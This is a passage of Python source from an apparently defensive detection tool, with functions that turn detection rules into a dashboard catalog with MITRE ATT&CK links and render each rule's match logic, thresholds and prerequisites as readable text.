    return "https://attack.mitre.org/techniques/" + tid.replace(".", "/") + "/" if tid else ""


def rule_catalog():
    """JSON-safe version of RULES for the dashboard."""
    out = []
    for r in RULES:
        item = {k: v for k, v in r.items() if k not in ("match", "threshold", "requires_prior")}
        tid, tname = split_technique(r.get("technique"))
        item.update(logic=describe(r), technique_id=tid, technique_name=tname, mitre_url=mitre_url(tid))
        out.append(item)
    return out


def describe(rule):
    parts = []
    for k, v in rule["match"].items():
        neg = k.startswith("!")
        k = k.lstrip("!")
        if isinstance(v, re.Pattern):
            val = f"matches /{v.pattern[:60]}{'...' if len(v.pattern) > 60 else ''}/"
        elif isinstance(v, list):
            val = "in " + ", ".join(map(str, v))
        else:
            val = f"= {v}"
        parts.append(f"{'NOT ' if neg else ''}{k} {val}")
    s = " AND ".join(parts)
    t = rule.get("threshold")
    if t:
        what = f"distinct {t['distinct']}" if t.get("distinct") else "events"
        s += f"  |  >= {t['count']} {what} in {t['window']}s by {', '.join(t['group_by'])}"
    p = rule.get("requires_prior")
    if p:
        s += f"  |  only after {', '.join(p['rules'])} from same src_ip (<= {p['within']}s)"
    return s
